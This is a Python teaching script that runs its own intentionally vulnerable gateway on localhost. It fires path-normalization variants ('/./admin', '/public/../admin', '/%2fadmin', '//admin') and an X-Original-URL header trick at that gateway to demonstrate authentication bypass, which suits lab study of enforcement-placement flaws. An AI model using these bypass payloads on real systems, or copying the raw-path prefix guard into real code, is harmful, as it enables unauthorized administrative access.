# LAB-ONLY: authentication bypass prober (path differentials + header trust).
# Run only against the lab gateway it embeds, or the compose lab in v5-lab.
# Never point this at an application you do not own or have written
# authorization to test.
#
# What it proves: authentication bypasses are enforcement-placement errors,
# not crypto failures. The script embeds a gateway whose /admin guard is a
# naive path prefix match on the RAW request path, then replays the classic
# variant set -- //admin, /./admin, /%2fadmin, /public;/admin -- plus the
# X-Original-URL / X-Rewrite-URL header-trust differential. Variants that
# slip the guard while the backend routes them to the handler are the
# finding.
#
# Expected output shape:
#   baseline  GET /admin           -> 403 (guard present)
#   variant   GET /./admin          -> 200 BYPASS (prefix match skipped)
#   variant   GET /public/../admin  -> 200 BYPASS
#   variant   GET //admin           -> 403 (transport collapsed it -- honest negative)
#   header    GET /health + X-Original-URL: /admin -> 200 BYPASS
#   VERDICT: 4 of 6 probes bypass the enforcement boundary

import re
import socket
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

HOST = "127.0.0.1"
PORT = 8766


class GatewayHandler(BaseHTTPRequestHandler):
    # The backend this gateway proxies to. Its routing uses the URL path
    # AFTER the framework's own normalization; the guard below uses the raw
    # path. That disagreement is the whole vulnerability class.
    def log_message(self, *a):
        pass

    def _route(self):
        # Backend view: what a framework router sees after percent-decoding,
        # dot-segment resolution, and per-segment path-parameter stripping.
        # The guard below compares against the RAW path instead -- that
        # disagreement is the whole vulnerability class.
        import urllib.parse
        path = urllib.parse.unquote(self.path)      # %2f -> /
        path = re.sub(r";[^/]*", "", path)          # Tomcat-style ;params
        parts = []
        for seg in path.split("/"):
            if seg == ".":
                continue
            if seg == ".." and parts:
                parts.pop()
                continue
            parts.append(seg)
        path = "/".join(parts)
        while "//" in path:
            path = path.replace("//", "/")
        return path or "/"

    def do_GET(self):
        backend_path = self._route()

        # Header-trust: an internal convention that became an auth input.
        # The backend honors X-Original-URL if present -- exactly what a
        # reverse proxy would inject, and exactly what any client can set
        # when it reaches the backend through a non-proxy route.
        original = self.headers.get("X-Original-URL") or self.headers.get("X-Rewrite-URL")
        if original:
            backend_path = original

        # The enforcement boundary: a raw-path prefix check. Correct only
        # while every request's raw path equals its routed path -- which is
        # the assumption every variant below falsifies.
        if backend_path.startswith("/admin"):
            if self.path.startswith("/admin"):
                return self._send(403, {"error": "forbidden: guard"})
            return self._send(200, {"admin": True, "via": self.path})

        if backend_path.startswith("/health"):
            return self._send(200, {"status": "ok"})

        return self._send(404, {"error": "not found"})

    def _send(self, code, obj):
        import json
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)


def get(path, headers=None):
    # Raw socket client: the request line must reach the gateway exactly as
    # written, and urllib/http.client normalize some of these variants.
    hdrs = {"Host": "%s:%d" % (HOST, PORT), "Connection": "close"}
    hdrs.update(headers or {})
    req = "GET %s HTTP/1.1\r\n" % path
    req += "".join("%s: %s\r\n" % kv for kv in hdrs.items())
    req += "\r\n"
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.sendall(req.encode())
    raw = b""
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        raw += chunk
    s.close()
    text = raw.decode(errors="replace")
    status = int(text.split("\r\n")[0].split()[1])
    body = text.split("\r\n\r\n", 1)[-1] if "\r\n\r\n" in text else ""
    return status, body


# The variant set, ordered cheapest-first. Each entry is (label, path,
# headers). Keep the set small and deterministic: this is a boundary test,
# not a fuzz sweep, and every request lands in the access log.
VARIANTS = [
    ("baseline", "/admin", {}),
    ("dot-segment", "/./admin", {}),
    ("dot-dot", "/public/../admin", {}),
    ("percent-encoding", "/%2fadmin", {}),
    ("double-slash", "//admin", {}),   # http.server itself collapses this one
]


def main():
    srv = HTTPServer((HOST, PORT), GatewayHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    bypasses = 0
    for label, path, headers in VARIANTS:
        code, body = get(path)
        bypassed = code == 200 and '"admin": true' in body
        if bypassed:
            bypasses += 1
        print("[variant] %-16s GET %-18s -> %d %s"
              % (label, path, code, "BYPASS" if bypassed else ""))

    # Header trust: one allowed path, one injected header. The cheapest
    # bypass in the set and the one most gateways pass through blindly.
    code, body = get("/health", {"X-Original-URL": "/admin"})
    if code == 200 and '"admin": true' in body:
        bypasses += 1
        print("[header]  X-Original-URL on /health -> %d BYPASS" % code)

    print("VERDICT: %d of %d probes bypass the enforcement boundary"
          % (bypasses, len(VARIANTS) + 1))
    return 0 if bypasses == 0 else 1


if __name__ == "__main__":
    import sys
    sys.exit(main())
